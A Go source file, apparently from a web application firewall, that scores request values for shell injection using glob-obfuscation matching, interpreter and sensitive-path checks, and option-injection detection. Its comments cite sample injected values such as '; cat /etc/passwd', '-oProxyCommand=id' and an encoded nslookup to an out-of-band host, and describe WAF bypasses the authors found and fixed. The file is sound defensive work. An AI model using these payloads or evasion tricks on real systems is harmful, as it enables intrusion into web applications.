		return ""
	}
	return string(b)
}

// globCounter counts what the token around a position is made of. Asked again
// further along the same token, it takes off what was passed instead of counting
// what remains.
type globCounter struct {
	at, end                     int
	wildcards, letters, slashes int
}

func (g *globCounter) add(c byte, n int) {
	switch {
	case c == '?' || c == '*':
		g.wildcards += n
	case c == '/':
		g.slashes += n
	case isWordByte(c):
		g.letters += n
	}
}

// token reports the end of a path-like token at i and how many wildcard bytes it
// contains.
func (g *globCounter) token(src []byte, i int) (end int, wildcards int) {
	// One exit, so every result is validated. An earlier version returned
	// directly on hitting a separator, which skipped the checks below entirely:
	// an ordinary Accept header — "…;q=0.9,image/avif,*/*;q=0.8" — was read as
	// a token with two wildcards and reported, blocking every browser that
	// sends one.
	if i < g.at || i >= g.end {
		*g = globCounter{at: i, end: i}
		for g.end < len(src) && !endsGlobToken(src[g.end]) {
			g.add(src[g.end], 1)
			g.end++
		}
	}
	for ; g.at < i; g.at++ {
		g.add(src[g.at], -1)
	}

	switch {
	case g.slashes == 0:
		// A glob with no '/' is matched against the working directory, not
		// PATH: "c?t" runs cat only if a file named cat sits in the cwd of a
		// web application, which it does not, and otherwise the shell tries a
		// command literally called "c?t". Hiding a command name needs a path,
		// "/???/c?t", and that is what this signal is for. Without the
		// requirement, two '*' or '?' in a run of punctuation after an '&' --
		// "6i5&Ap*md#*7", a password a generator produced -- was a command.
		return g.end, 0
	case g.letters == 0:
		// Pure punctuation globs nothing. "*/*" is a media range, not a command
		// whose name was hidden.
		return g.end, 0
	case g.wildcards*4 < g.end-i:
		// A lone wildcard is a glob someone typed; a token that is mostly
		// wildcards is a command name that was deliberately not typed.
		return g.end, 0
	default:
		return g.end, g.wildcards
	}
}

func endsGlobToken(c byte) bool {
	switch c {
	case ';', '|', '&', '`':
		return true
	}
	return isSpace(c)
}

// maxGlobName bounds the basename globbedCommandPath will match. The longest
// command in the vocabulary is shorter, and a cap keeps a hostile value from
// making the match quadratic.
const maxGlobName = 24

// globbedCommandPath reports whether the token at i is a path whose basename is
// a glob matching a known command or interpreter, and where the token ends.
//
// The technique is wildcard obfuscation, from the "WAF evasion techniques"
// write-ups that introduced "/???/c?t" ("/usr/bin/who*mi", "/bin/c?t"): the
// shell expands the glob against the directory, so the command runs without
// its name ever appearing in the request. globToken
// catches the form where the wildcards dominate; this catches the form where
// the directory is spelled out and only the name is hidden.
//
// The token must be an absolute path whose directories are spelled in
// ordinary path bytes. A backslash reads as a separator in some of the
// interpretations a value is evaluated under, so without that requirement a
// generated password -- "kIn\\L*" -- became the path "kIn/L*", and "L*" globs
// ls.
func globbedCommandPath(src []byte, i int) (end int, ok bool) {
	if i >= len(src) || src[i] != '/' {
		return i, false
	}
	base := i + 1
	for end = base; end < len(src) && !isSpace(src[end]); end++ {
		c := src[end]
		if c == ';' || c == '|' || c == '&' || c == '`' {
			break
		}
		if c == '/' {
			for _, d := range src[base:end] {
				if !isWordByte(d) && d != '.' && d != '-' && d != '?' && d != '*' {
					return end, false
				}
			}
			base = end + 1
		}
	}
	name := src[base:end]
	if len(name) == 0 || len(name) > maxGlobName {
		return end, false
	}
	wild, letters := 0, 0
	for _, c := range name {
		switch {
		case c == '?' || c == '*':
			wild++
		case isWordByte(c):
			letters++
		default:
			return end, false
		}
	}
	if wild == 0 || letters == 0 {
		return end, false
	}
	for word := range commands {
		if globMatch(name, word) {
			return end, true
		}
	}
	for word := range interpreters {
		if globMatch(name, word) {
			return end, true
		}
	}
	return end, false
}

// globMatch reports whether pattern, with '?' for one byte and '*' for any
// run, matches word, folding the pattern's case. It is the iterative
// single-backtrack matcher, linear in practice and bounded by maxGlobName.
func globMatch(pattern []byte, word string) bool {
	p, w := 0, 0
	star, mark := -1, 0
	for w < len(word) {
		switch {
		case p < len(pattern) && (pattern[p] == '?' || fold(pattern[p]) == word[w]):
			p++
			w++
		case p < len(pattern) && pattern[p] == '*':
			star, mark = p, w
			p++
		case star >= 0:
			p = star + 1
			mark++
			w = mark
		default:
			return false
		}
	}
	for p < len(pattern) && pattern[p] == '*' {
		p++
	}
	return p == len(pattern)
}

// isStoredCommandLine reports whether the value is a command line from its
// first byte, rather than data that a separator turned into one.
//
// Only the first token is consulted. "cat VERSION | tr" is a pipeline someone
// saved; "1.1.1.1; cat /etc/passwd" is a hostname field with a command appended
// to it, and the difference is entirely in what comes first.
func isStoredCommandLine(src []byte) bool {
	i := 0
	for i < len(src) && isSpace(src[i]) {
		i++
	}
	if i >= len(src) {
		return false
	}

	// An absolute interpreter path: "/bin/sh -c ...", "/usr/bin/python x.py".
	if src[i] == '/' {
		j := i
		for j < len(src) && !isSpace(src[j]) {
			j++
		}
		seg := src[i:j]
		for k := len(seg) - 1; k >= 0; k-- {
			if seg[k] == '/' {
				return interpreters[plainWord(seg[k+1:])]
			}
		}
		return false
	}

	end, word := commandWord(src, i)
	if end == i || word == "" {
		return false
	}
	// It must be a bare invocation, not a value that happens to start with a
	// command name followed by punctuation: "cat," and "id=5" are not commands.
	if end < len(src) && !isSpace(src[end]) {
		return false
	}
	return commands[word]
}

// inBinaryDir reports whether the "/name" starting at slash sits directly inside
// a binary directory — /bin/sh, /usr/sbin/sh — rather than being the last
// component of some other path.
//
// This used to ask only whether the slash was preceded by a non-space byte, and
// call that "a path component". Any URL with two or more components ending in an
// interpreter name satisfied it, so "/api/v1/dash" and
// "https://app.example.com/dash" each scored 5 and blocked on their own while
// "/dash" alone did not: the false positive appeared when a route acquired a
// prefix. "dash" is the Debian Almquist shell, so the name really is an
// interpreter — the mistake was treating "preceded by anything" as evidence that
// the value names an executable.
//
// What makes /bin/sh an executable is the directory it is in, and no web route
// serves its content out of /bin. Requiring the parent component to be bin or
// sbin keeps every real interpreter path and drops the routes, and it mirrors the
// reasoning already applied to what *follows* the name a few lines above.
//
// A value naming an interpreter somewhere writable — "/tmp/sh", "./sh" — no
// longer scores here on its own. That is deliberate: reaching it requires having
// already written a binary onto the host, and in command position it is still
// caught by SignalCommandPosition, which resolves the last component of any path.
//
// No allocation and no case folding, for the same reason as the caller: /BIN/SH
// does not resolve on a case-sensitive filesystem.
func inBinaryDir(src []byte, slash int) bool {
	if slash == 0 {
		return false
	}
	// Walk back over the parent component, which ends at slash-1.
	end := slash
	i := slash - 1
	for i >= 0 && isWordByte(src[i]) {
		i--
	}
	// The component must be non-empty and itself introduced by a separator, so
	// that "abin/sh" and "combin/sh" do not read as /bin/sh.
	if i+1 == end || (i >= 0 && src[i] != '/') {
		return false
	}
	switch string(src[i+1 : end]) {
	case "bin", "sbin":
		return true
	}
	return false
}

// scanPaths looks for interpreter paths and sensitive files.
func scanPaths(src []byte, mark func(Signal, int, int)) {
	for i := 0; i < len(src); i++ {
		if src[i] != '/' {
			continue
		}
		j := i + 1
		for j < len(src) && isWordByte(src[j]) {
			j++
		}
		// Compared without folding case, and that is a correctness decision
		// rather than an optimisation. "/bin/SH" does not resolve on a
		// case-sensitive filesystem, so folding would add surface with no
		// corresponding attack — and it would break the prefilter, because the
		// declared literals are the lowercase paths. The fuzz harness found
		// exactly that: "0/nC" scored as an interpreter path while no literal
		// covered it, so the rule could never have fired on it in practice.
		// What follows the name decides whether it *is* the executable or merely
		// a directory or a stem. "/bin/sh" ends there; "/static/js/node.min.js"
		// continues into an extension and "/js/node/x" into another component,
		// and neither runs an interpreter. Without this the signal fired on any
		// URL carrying a bundled asset — /static/js/node.min.js is on a large
		// share of the web — and it is worth 5 on its own, so it blocked.
		if j < len(src) && (src[j] == '.' || src[j] == '/') {
			continue
		}
		if interpreters[plainWord(src[i+1:j])] && inBinaryDir(src, i) {
			// The directory is what makes this an executable rather than a route.
			mark(SignalInterpreterPath, i, j-i)
		}
	}
	for _, p := range sensitivePaths {
		if j := indexFolded(src, p); j >= 0 {
			mark(SignalSensitivePath, j, len(p))
		}
	}
}

// scanOptionInjection looks for a dangerous command-line option name glued to
// its "=", the shape argv injection into git, ssh, tar or rsync takes.
//
// The "=" is the anchor and the whole point. A bare "ProxyCommand" is a word
// that appears in ssh documentation; "ProxyCommand=" is an assignment, and no
// benign request value contains it. Anchoring on "=" is what lets the name alone
// stay out of prose without a separate value-shape check, and it is why the
// declared literals carry the "=" too — a more selective automaton for free.
func scanOptionInjection(src []byte, mark func(Signal, int, int)) {
	for e := 0; e < len(src); e++ {
		if src[e] != '=' {
			continue
		}
		for _, name := range dangerousOptions {
			p := e - len(name)
			if p < 0 || !equalFoldASCII(src[p:e], name) {
				continue
			}
			if optionNameStart(src, p) {
				mark(SignalOptionInjection, p, len(name)+1)
			}
			// At most one name ends at this '='; none is a suffix of another.
			break
		}
	}
}

// optionNameStart reports whether the option name beginning at p sits where it
// reads as an injected option rather than as the tail of an ordinary word.
//
// A name preceded by nothing, by punctuation, or by a "-o"-style glued short
// option is a real option boundary: "core.sshCommand=", "--upload-pack=",
// "-o ProxyCommand=", and ssh's glued "-oProxyCommand=" all qualify. A name
// preceded by letters does not — "getProxyCommand=1" is a field that merely ends
// in the same bytes, and this check is the whole reason it is not a false
// positive.
func optionNameStart(src []byte, p int) bool {
	if p == 0 {
		return true
	}
	c := src[p-1]
	if !isWordByte(c) {
		// '.', '-', '/', space, quotes, ',' — punctuation an option name follows.
		return true
	}
	// A word byte precedes it. The one legitimate case is ssh's glued short
	// option "-oProxyCommand=id", a single option letter between the dash and the
	// name; anything else is a longer word ending in these bytes.
	return p >= 2 && src[p-2] == '-' && isLetter(c)
}

// ---- byte helpers -----------------------------------------------------------

func fold(c byte) byte {
	if c >= 'A' && c <= 'Z' {
		return c + ('a' - 'A')
	}
	return c
}

func isWordByte(c byte) bool {
	return (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
		(c >= '0' && c <= '9') || c == '_'
}

func isDigit(c byte) bool { return c >= '0' && c <= '9' }

func isLetter(c byte) bool {
	return (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z')
}

func isSpace(c byte) bool {
	switch c {
	case ' ', '\t', '\n', '\r', '\v', '\f':
		return true
	}
	return false
}

func indexByte(b []byte, c byte) int {
	for i := range b {
		if b[i] == c {
			return i
		}
	}
	return -1
}

func hasPrefix(b []byte, s string) bool {
	if len(b) < len(s) {
		return false
	}
	for i := range len(s) {
		if b[i] != s[i] {
			return false
		}
	}
	return true
}

func indexFolded(b []byte, s string) int {
	for i := 0; i+len(s) <= len(b); i++ {
		ok := true
		for k := range len(s) {
			if fold(b[i+k]) != s[k] {
				ok = false
				break
			}
		}
		if ok {
			return i
		}
	}
	return -1
}

// plainWord returns a short token verbatim, without folding case.
func plainWord(w []byte) string {
	if len(w) == 0 || len(w) > maxTokenLen {
		return ""
	}
	return string(w)
}

// ---- operator ---------------------------------------------------------------

// Operator adapts the detector to the rule engine, so it is prefiltered,
// metered, and reported like every other rule.
func Operator() rules.Operator { return &operator{d: New(), threshold: Threshold} }

// OperatorAt returns an operator that reports at a caller-chosen score.
//
// This is how a rule earns a confidence tier below High out of the *same*
// evidence, rather than by writing a second, sloppier detector. Lower is more
// sensitive and less certain; a ruleset that lowers it is opting into false
// positives it has decided it can absorb, and that decision belongs to whoever
// runs the traffic.
func OperatorAt(threshold int) rules.Operator {
	return &operator{d: New(), threshold: threshold}
}

type operator struct {
	d         *Detector
	threshold int
}

func (o *operator) Name() string { return "detect_shelli" }

// Eval scores the value, covering all of it rather than its first maxScan bytes.
//
// The windowing is the fix for a padding bypass. AnalyzeIn bounds its work at
// maxScan and used to do it by truncating, which is sound reasoning about how
// long a payload is and wrong about where it sits: ";whoami" after 128 KiB of
// ordinary text scored nothing, while the same bytes at offset zero score 5.
// See internal/scan.
func (o *operator) Eval(_ *rules.EvalContext, value []byte) (rules.Match, bool) {
	// Deliberately not consulting the parameter name any more.
	//
	// This operator used to lift the stored-command-line suppression when
	// ctx.Key was a sink, which made it able to report on values carrying none
	// of its literals -- "cmd=id" -- and therefore made that path unreachable
	// through the prefilter. A rule that can only fire on values the automaton
	// drops is not a rule. SinkOperator now covers the key-anchored case
	// properly, by keying on the name the automaton *can* match, so this one
	// answers the question it can actually be scheduled for.
	var match rules.Match
	var found bool
	scan.Windows(value, maxScan, func(off int, w []byte) bool {
		v := o.d.AnalyzeIn(w, false)
		if v.Score < o.threshold {
			return true
		}
		// The span is relative to the window; an audit log wants it relative to
		// the value the caller passed in.
		match = rules.Match{Span: types.SpanOf(off+int(v.Span.Off), int(v.Span.Len))}
		found = true
		return false
	})
	return match, found
}

// Literals are the byte sequences without which no scoring signal can fire.
//
// Selectivity is the whole difficulty here, because shell injection keys on
// punctuation that ordinary HTTP is full of. A first version declared "/" and
// "{" — which made every request path and every JSON body a candidate, and
// broke the SLO that benign traffic evaluates zero rules. Neither is needed:
//
//   - every command-position signal requires a separator, so the separators
//     cover them without "/";
//   - brace expansion is read as a command position, so "{" is unnecessary;
//   - the only signal that fires without a separator is an interpreter path,
//     so those are named specifically rather than by their leading slash.
//
// The weak signals never fire alone *at the default threshold* and always need
// a separator alongside, so at that threshold they need no literals of their
// own.
//
// That qualifier was missing and it mattered. A weak signal weighs 3, and the
// Medium tier runs OperatorAt(3) -- where one alone reaches the bar. So the
// suspicious rule could report on "/etc/passwd" with no separator anywhere, and
// its declared literals covered none of it: the rule was unreachable through
// the prefilter for exactly the values it exists to catch.
//
// The harness that should have caught this existed, and tested Operator() --
// the default threshold, where the reasoning holds. **A contract checked on one
// instance of a configurable thing is not checked.**
func (o *operator) Literals() ([]string, bool) {
	lits := []string{
		";", "|", "&", "`", "\n",
		"${", "$'", "$(", "$IFS",
		"/sh", "/bash", "/zsh", "/ksh", "/csh", "/dash", "/ash",
		"/busybox", "/python", "/perl", "/ruby", "/php", "/node",
		"/nc", "/ncat", "/netcat",
	}
	// Option-injection names, unconditionally: the signal weighs 5 and so reaches
	// even the default threshold alone, which means its literals are always
	// required, not only at the lower Medium bar. Each is the name glued to its
	// "=", the exact byte sequence scanOptionInjection fires on, so the automaton
	// gate is both sound (no scoring value lacks it) and selective (it appears in
	// no benign request). Derived from dangerousOptions, never restated, so the
	// list cannot drift from the classifier.
	for _, name := range dangerousOptions {
		lits = append(lits, string(name)+"=")
	}
	// At a threshold a weak signal can reach alone, its own literals become
	// required. Sensitive paths are the only weak signal that fires without a
	// separator; a bare variable in command position needs one, and separators
	// are declared above.
	if o.threshold <= weightOf(SignalSensitivePath) {
		lits = append(lits, sensitivePaths...)
	}
	return lits, true
}

// Cost prices one analysis: four passes with local lookahead.
func (o *operator) Cost() types.Fuel { return types.CostLiteralMatch * 7 }

// leadingSpace returns the index of the first non-space byte.
func leadingSpace(src []byte) int {
	i := 0
	for i < len(src) && isSpace(src[i]) {
		i++
	}
	return i
}

// commandSinkParams are parameter names an application hands to a shell.
//
// Short and closed on purpose. Every entry lifts a false-positive suppression,
// so a wrong one costs blocked traffic -- which is why "action", "task" and
// "query" are deliberately absent even though plugins use them for the same
// thing. These are the names whose only reading is "run this".
var commandSinkParams = map[string]bool{
	"cmd": true, "command": true, "commands": true, "cmdline": true,
	"exec": true, "execute": true, "shell": true, "shell_exec": true,
	"system": true, "popen": true, "proc": true, "spawn": true,
	"ping": true, "host_cmd": true, "run_cmd": true, "do_cmd": true,
}

// isCommandSinkParam reports whether key names a parameter handed to a shell.
//
// Array-style keys arrive as "cmd[]" from PHP-shaped forms, and PHP delivers
// them as an array whose element is the value -- the same parameter, spelled
// the way a language that supports repeated fields spells it. A red-team pass
// found "cmd[]=id" walking through while "cmd=id" was blocked, which is a
// difference in notation rather than in what the application does with it.
// core.matchesParam already strips this for the other sink rules.
func isCommandSinkParam(key string) bool {
	if key == "" || len(key) > 32 {
		return false
	}
	if n := len(key); n > 2 && key[n-2] == '[' && key[n-1] == ']' {
		key = key[:n-2]
	}
	if commandSinkParams[key] {
		return true
	}
	lower := make([]byte, 0, len(key))
	for i := 0; i < len(key); i++ {
		c := key[i]
		if c >= 'A' && c <= 'Z' {
			c += 'a' - 'A'
		}
		lower = append(lower, c)
	}
	return commandSinkParams[string(lower)]
}

// SinkOperator scores the value of a parameter whose *name* says it is handed
// to a shell.
//
// # Why the ordinary operator cannot reach these
//
// It is nominated by the prefilter, which scans values for the literals this
// detector declares -- separators and interpreter paths. "cmd=id" contains
// none of them, so the rule is never a candidate and AnalyzeIn is never
// called. The detector scores "id" at exactly the threshold in sink mode and
// has done all along; nothing ever handed it the value.
//
// That gap was recorded in .serena/memories/decisions.md as an open engine
// question -- "how does a key-anchored rule get scheduled without becoming
// unconditional" -- and the answer was already in the engine. An operator can
// read its siblings, so the rule keys on the *name*: it targets ARGS_NAMES and
// declares the sink names as its literals, which the automaton matches against
// the name. Having been nominated, it fetches the value beside it.
//
// The nomination is cheap and rare because these names are specific. A form
// with no parameter called cmd, exec or shell never nominates this rule at all.
//
// # Direction of evidence
//
// The sibling value is attacker-controlled, and it is used to *convict*: a
// parameter named cmd whose value is a command line is evidence against the
// request. It never acquits. That is the direction rules.EvalContext documents
// as sound (docs/RULES.md §4).
func SinkOperator() rules.Operator { return &sinkOperator{d: New(), threshold: Threshold} }

type sinkOperator struct {
	d         *Detector
	threshold int
}

func (o *sinkOperator) Name() string { return "shelli_command_sink" }

func (o *sinkOperator) Eval(ctx *rules.EvalContext, value []byte) (rules.Match, bool) {
	// Nominated by the argument *name*, so the value handed in is the name.
	if ctx == nil || ctx.Target.Kind != types.TargetArgNames {
		return rules.Match{}, false
	}
	if !isCommandSinkParam(ctx.Key) {
		return rules.Match{}, false
	}
	v, ok := ctx.SiblingValue(ctx.Key)
	if !ok || len(v) == 0 {
		return rules.Match{}, false
	}
	if o.d.AnalyzeIn(v, true).Score >= o.threshold {
		return rules.WholeValue(value), true
	}

	// Then the decoded reading.
	//
	// This rule carries no transform chain, because it is nominated by the
	// argument *name* and names arrive decoded. The value it then goes and reads
	// does not, and the application will decode it before handing it to a shell
	// -- so analysing only the raw bytes reads a different string than the one
	// that executes. Percent-encoding the spaces was enough to evade:
	//
	//	cmd=nslookup oast.example.com     blocked
	//	cmd=nslookup%20oast.example.com   allowed
	//
	// CVE-2023-45878 in the nuclei corpus is exactly that shape. It survived
	// because the obvious test case does not show it: "cat%20/etc/passwd" was
	// always caught, since scanPaths finds /etc/passwd at any spacing. Only a
	// payload whose sole signal is command-position structure -- which needs the
	// space to delimit tokens -- slipped through.
	//
	// Both readings are evaluated rather than just the decoded one, because
	// decoding can erase evidence as easily as it can reveal it (CLAUDE.md §2:
	// canonicalization is multi-interpretation, never one "the" form).
	if decodable(v) {
		var stack [512]byte
		dst := stack[:0]
		if need := transform.URLDecode.MaxOutputLen(len(v)); need > len(stack) {
			dst = make([]byte, 0, need)
		}
		if dec, changed := transform.URLDecode.Apply(dst, v); changed {
			if o.d.AnalyzeIn(dec, true).Score >= o.threshold {
				return rules.WholeValue(value), true
			}
		}
	}

	// And the folded reading, for the same reason as the decoded one.
	//
	// A rule that fetches a sibling value bypasses the engine's reading
	// enumeration -- the engine builds readings for the value it is *given*, and
	// this operator was given a name and went and read something else. So the
	// readings it needs have to be asked for, and the gap that showed it was a
	// fullwidth backtick: rule 4010 fired on the folded reading of
	// "1.1.1.1｀whoami｀" while this rule, the only one that scores a backtick
	// around a bare word, never saw the fold and let it past.
	if folded, changed := interpret.FoldBestFit(nil, v); changed {
		if o.d.AnalyzeIn(folded, true).Score >= o.threshold {
			return rules.WholeValue(value), true
		}
	}
	return rules.Match{}, false
}

// decodable reports whether a value could decode to something different, so the
// second reading is only built when there is a reason to.
func decodable(v []byte) bool {
	for _, c := range v {
		if c == '%' || c == '+' {
			return true
		}
	}
	return false
}

// Literals are the sink parameter names, because the name is what this operator
// is nominated on. A request with no parameter called any of these cannot
// match, which is what keeps it off ordinary traffic entirely.
func (o *sinkOperator) Literals() ([]string, bool) {
	out := make([]string, 0, len(commandSinkParams))
	for name := range commandSinkParams {
		out = append(out, name)
	}
	sort.Strings(out)
	return out, true
}

func (o *sinkOperator) Cost() types.Fuel { return types.CostLiteralMatch * 7 }
